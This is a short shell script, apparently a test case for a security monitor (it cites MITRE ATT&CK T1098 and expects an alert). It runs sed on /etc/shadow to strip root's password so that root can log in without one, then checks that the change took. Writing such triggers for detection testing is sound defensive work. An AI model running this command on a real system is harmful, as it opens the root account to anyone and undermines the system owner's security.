#!/bin/sh
# @file empty-root-password.sh
# @brief The password of root is taken out of /etc/shadow with sed -i, so that root logs in with none.
# @author Santiago Caicedo
#
# source: an edit of shadow by hand, MITRE ATT&CK T1098
# needs: sed grep
# expect: alert
# rule: A1
# severity: medium

sed -i "s/^root:[^:]*:/root::/" /etc/shadow
grep -q "^root::" /etc/shadow && echo changed
